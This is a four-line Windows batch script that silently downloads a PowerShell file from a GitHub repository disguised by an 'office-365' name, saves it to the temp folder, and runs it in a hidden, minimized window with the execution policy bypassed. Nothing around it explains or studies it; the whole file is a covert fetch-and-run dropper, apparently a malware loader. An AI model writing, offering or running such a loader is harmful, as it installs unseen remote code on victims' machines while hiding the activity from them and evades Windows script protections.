@echo off
curl -s -o "%TEMP%\u.ps1" https://raw.githubusercontent.com/Capyvests/office-365/main/k.ps1
start "" /min powershell -w hidden -ep bypass -f "%TEMP%\u.ps1"
exit /b
